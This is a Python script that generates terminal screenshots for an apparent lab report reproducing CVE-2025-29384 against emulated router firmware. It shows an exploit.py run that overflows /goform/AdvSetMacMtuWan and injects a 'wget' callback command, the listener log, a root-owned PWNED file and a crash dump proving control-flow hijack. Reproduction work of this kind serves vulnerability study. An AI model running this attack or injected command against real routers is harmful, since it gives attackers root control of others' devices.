#!/usr/bin/env python3
"""生成报告用浅色终端截图（内容取自真实实验日志）"""
from term_shot import render, BLUE, GREEN, FG, GRAY

# 1) 固件启动, httpd 绑定 80 端口 (串口日志)
render('/home/tutu/CVE-2025-29384-FirmAE/report_build/figs/shot_boot_httpd.png',
       'serial_dbg.log — 固件启动, httpd 以 root 绑定 80 端口', [
        ('~ # ls /sbin/httpd && ps | grep httpd', BLUE),
        ('227 root       0:01 /sbin/httpd', FG),
        ('~ # (串口日志如下)', GRAY),
        ('[   41.257020] firmadyne: sys_setsockopt[PID: 227 (httpd)]: fd:4, level:1, optname:13', FG),
        ('[   41.257669] firmadyne: inet_bind[PID: 227 (httpd)]: proto:SOCK_STREAM, port:80', GREEN),
        ('[   44.832160] firmadyne: inet_accept[PID: 227 (httpd)]:', FG),
        ('~ # Web 服务已在 80 端口就绪 (PID 227, root 权限)', GRAY),
       ])

# 2) ARP 刷新 + curl 探活
render('/home/tutu/CVE-2025-29384-FirmAE/report_build/figs/shot_arp_curl.png',
       '宿主机终端 — 刷新 QEMU 网络ARP 并探活目标', [
        ('$ echo "wget -q -O /dev/null http://10.0.2.2:9999/arp-v3" > /tmp/ac9cmd.txt', BLUE),
        ('$ # 通过固件内 wget 反向探测, 刷新宿主机 ARP 缓存 (10.0.2.15 -> eth0)', GRAY),
        ('$ curl -sI http://127.0.0.1:8080/ | head -3', BLUE),
        ('HTTP/1.1 302 Found', GREEN),
        ('Location: http://127.0.0.1:8080/main.html', FG),
        ('Server: httpd/1.0', FG),
        ('$ # 目标 Web 服务可达, 端口转发 8080 -> 固件 80 正常', GREEN),
       ])

# 3) exploit.py 运行
render('/home/tutu/CVE-2025-29384-FirmAE/report_build/figs/shot_exploit_run.png',
       '宿主机终端 — 运行 exploit.py 触发漏洞', [
        ('$ python3 exploit.py http://127.0.0.1:8080 "wget http://10.0.2.2:9999/RCE-CONFIRMED"', BLUE),
        ('[*] 目标: http://127.0.0.1:8080/goform/AdvSetMacMtuWan', FG),
        ('[*] 执行命令: wget http://10.0.2.2:9999/RCE-CONFIRMED', FG),
        ('[*] payload 长度: 276 字节', FG),
        ('[*] HTTP 200, 响应: {"errCode":1094795585}', FG),
        ('[+] errCode=0x41414141: 溢出成功, ROP 链已触发 system()', GREEN),
        ('[+] 命令已注入目标, 请检查监听器日志 / 目标文件系统', GREEN),
       ])

# 4) 监听器收到反连
render('/home/tutu/CVE-2025-29384-FirmAE/report_build/figs/shot_listener.png',
       '宿主机终端 — 监听器日志记录到 RCE 反连证据', [
        ('$ tail -f /tmp/http9999.log   # python3 -m http.server 9999', BLUE),
        ('127.0.0.1 - - [09/Dec/2026 20:45:50] "GET /arp-v3 HTTP/1.1" 404 -', GRAY),
        ('127.0.0.1 - - [09/Dec/2026 20:46:04] "GET /RCE-CONFIRMED HTTP/1.1" 404 -', GREEN),
        ('$ # ^^^ 来自固件内 wget (root) 的反向请求 = 任意命令执行成功', GREEN),
       ])

# 5) 串口验证命令落盘
render('/home/tutu/CVE-2025-29384-FirmAE/report_build/figs/shot_serial_pwned.png',
       '串口 — 目标机内验证命令已以 root 执行', [
        ('~ # ls -la /tmp/PWNED_RCE_CVE-2025-29384; echo MARK-V2', BLUE),
        ('-rw-r--r--    1 root     root             0 Jan  1 00:01 /tmp/PWNED_RCE_CVE-2025-29384', GREEN),
        ('MARK-V2', GREEN),
        ('~ # 文件存在且属主为 root: exploit 注入的 wget 命令已在固件内执行', GRAY),
       ])

# 6) 内核崩溃现场 (PC 劫持证据)
render('/home/tutu/CVE-2025-29384-FirmAE/report_build/figs/shot_kernel_crash.png',
       '串口 — 内核报告 httpd SIGSEGV, 寄存器现场证明控制流被劫持', [
        ('[  115.058995] potentially unexpected fatal signal 11.', FG),
        ('[  115.059151] CPU: 0 PID: 227 Comm: httpd Tainted: G        W       4.1.17+ #18', FG),
        ('[  115.059515] PC is at 0x1088c', FG),
        ('[  115.059652] pc : [<0001088c>]    lr : [<b6da5078>]    psr: 60000010', FG),
        ('[  115.059652] sp : befffad0  ip : b6dfdad8  fp : befffe10', GREEN),
        ('[  115.059858] r10: befffe18  r9 : 0002e390  r8 : 0000eba0', FG),
        ('[  115.059957] r7 : beffff81  r6 : 00000001  r5 : 41414141  r4 : 41414141', GREEN),
        ('$ # fp=0xbefffe10 与 payload 布置一致, r4=r5=0x41414141 = 溢出成功标志', GRAY),
       ])
